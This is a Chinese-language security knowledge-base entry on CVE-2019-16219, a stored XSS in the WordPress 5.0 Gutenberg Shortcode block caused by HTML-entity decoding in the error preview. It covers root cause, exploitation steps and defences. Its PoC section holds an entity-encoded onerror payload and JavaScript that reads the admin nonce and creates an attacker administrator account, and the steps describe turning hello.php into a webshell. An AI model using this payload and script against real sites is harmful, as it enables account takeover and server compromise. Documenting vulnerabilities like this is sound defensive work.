---
id: web-generic-xss-wordpress-gutenberg-shortcode-entity-decode-stored-xss
title: WordPress 5.0 Gutenberg Shortcode 块存储型 XSS（CVE-2019-16219）：HTML 实体在错误预览中被解码，投稿者注入 onerror，管理员触发后建管理员账号并改插件 getshell
type: scenario
domain: web
path: web/generic/xss
technique: wordpress-gutenberg-shortcode-html-entity-decode-stored-xss
tags:
- xss
- stored-xss
- wordpress
- gutenberg
- shortcode
- html-entity
- privilege-escalation
- webshell
- cve-2019-16219
cve:
- CVE-2019-16219
affected_versions: WordPress 5.0–5.0.4、5.1、5.1.1（正文明确；译者注实际延续到 5.0.5）
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1265
  verified_at: '2026-12-14T18:39:51+08:00'
  notes: 已对照原文核对：Gutenberg Shortcode 块 HTML 实体在错误预览解码、source:'text'→'html' 修复、投稿者低权限存储+管理员预览触发、wpaddadmin.js 建 attacker 管理员、hello.php 改 webshell 均与原文一致；受影响版本按原文 5.0–5.0.4/5.1/5.1.1（译者注延续到 5.0.5）设置正确；未复跑 WordPress 环境。
url: /docs/web/generic/xss/web-generic-xss-wordpress-gutenberg-shortcode-entity-decode-stored-xss/
draft: false
kb_aliases:
- CVE-2019-16219
- WordPress 5.0 存储型 XSS
- Gutenberg 短代码 XSS
- Shortcode 错误预览 XSS
- HTML 实体解码 XSS
- 投稿者 XSS 提权
---

## 一句话结论

WordPress 5.0 的 Gutenberg 编辑器在 Shortcode 块中遇到 HTML 编码字符（如 `&lt;`）时，会在“块包含未预期内容”的错误预览里把实体解码成 `<` 再渲染；拥有投稿者（Contributor）及以上权限的攻击者把 `&gt;&lt;img src=1 onerror=...&gt;` 存进 Shortcode 块，受害者（含管理员）查看/预览该文章时即触发存储型 XSS；管理员会话可被用来创建新管理员账号并把插件 PHP 改成 webshell，进而控制服务器（CVE-2019-16219，影响 WordPress 5.0–5.0.4、5.1、5.1.1，译者注实际延续到 5.0.5）。

## 原理

- **编辑器与前端解码不一致**：Shortcode 块把内容按文本保存；当块被判定为“未预期/无效内容”时，Gutenberg 渲染错误预览，并在该路径上把 `&lt;`/`&gt;` 等 HTML 实体解码为 `<`/`>` 再拼进预览 DOM。
- **属性来源是 text**：修复前 `block-library.js` 中 shortcode 的 `attributes` 定义 `source: 'text'`，前端解析 shortcode 属性时按文本取出后再解码 `<`，使实体编码的标签被还原成真实 HTML；修复后改为 `source: 'html'`，不再解码。
- **存储型与权限**：投稿者即可创建/编辑文章并插入 Shortcode 块，payload 随文章持久化；管理员在编辑器预览或前台查看文章时触发，属于“低权限存储、高权限触发”的存储型 XSS。
- **绕过过滤器**：payload 以 HTML 实体形式（`&gt;&lt;img ...&gt;`）进入，编辑器的 XSS 过滤器看到的是文本；错误预览解码后才变成可执行标签，`"><img src=1 onerror=...>` 利用引号闭合跳出属性/文本上下文。
- **同源利用**：XSS 在 WordPress 后台同源执行，可读取 `/wp-admin/user-new.php` 页面中的 `_wpnonce_create-user`，再 POST `action=createuser&role=administrator` 创建攻击者管理员；拿到管理员后可编辑插件/主题 PHP（如 `hello.php`）为 webshell，升级为服务器控制。
- **为什么成立**：安全校验发生在“文本”阶段，危险解码发生在“预览/渲染”阶段，两个阶段对同一份 shortcode 内容的解释不同，形成典型的存储型 XSS 解析差异。

## 触发条件

- WordPress 5.0–5.0.4、5.1、5.1.1（正文；译者验证实际延续到 5.0.5），使用默认 Gutenberg 编辑器。
- 攻击者拥有投稿者或更高权限，可创建含 Shortcode 块的文章。
- 受害者（最好是管理员）在编辑器中预览该文章或在前台查看。
- 页面未部署能拦截内联事件处理器（`onerror`）的 CSP。

## 利用步骤

1. 以投稿者登录，新建文章，插入 Shortcode 块。
2. 填入实体编码 payload（示例）：`&gt;&lt;img src=1 onerror=alert(document.domain)&gt;`；编辑器提示“此区块包含未预期的或无效的内容”，预览时实体被解码。
3. 在预览中确认 `onerror` 执行；若被过滤，调整引号闭合与实体形式（`&#x3c;`、`&lt;`）。
4. 管理员接管：在外部托管 JS，通过 XSS 加载；JS 先 GET `/wp-admin/user-new.php` 取 nonce，再 POST 创建 `attacker/attacker` 管理员。
5. 用新管理员登录，进入插件编辑器把 `hello.php` 等文件改为 webshell，执行系统命令。
6. 修复验证：升级到已修复版本，确认 `block-library.js` 中 shortcode 属性 `source` 已为 `'html'`。

## PoC

```text
Shortcode 块内容（HTML 实体编码）：
&gt;&lt;img src=1 onerror=alert(document.domain)&gt;
```

```javascript
// 管理员触发后创建 administrator/administrator 账号
var x = new XMLHttpRequest();
x.open('GET', '/wp-admin/user-new.php', false); x.send();
var nonce = /ser" value="([^"]*?)"/g.exec(x.responseText)[1];
var p = 'action=createuser&_wpnonce_create-user=' + nonce +
        '&user_login=attacker&email=attacker@site.com&pass1=attacker&pass2=attacker&role=administrator';
x = new XMLHttpRequest();
x.open('POST', '/wp-admin/user-new.php', true);
x.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
x.send(p);
```

## 变体与关联

- 关联：[[web-generic-xss-wordpress-oembed-iframe-title-attribute-breakout]]（CVE-2020-4046 存储型 XSS，同样走“管理员预览触发 → 改插件 getshell”，根因与入口不同）。
- 变体：实体编码形式（`&lt;`/`&#x3c;`/`&#60;`）、事件处理器（`onerror`/`onload`/`onfocus`）、投递方式（文章预览、待审稿、前台查看）。
- 边界：已修复版本（`source: 'html'`）不再解码；严格 CSP 可阻止内联事件；受害者非管理员时只能做同权限操作。

## 检测与防御

- 检测：低权限用户文章/Shortcode 块中出现 `&lt;`、`&gt;`、`&#x3c;` 等实体与 `onerror`/`onload` 组合；后台出现异常新建管理员；插件/主题文件被编辑。
- 防御：升级 WordPress 到修复版本；最小权限（不需要时移除投稿者角色）；`DISALLOW_FILE_EDIT` 禁用后台文件编辑器；部署 CSP 限制内联脚本；审计新管理员账号与插件变更。
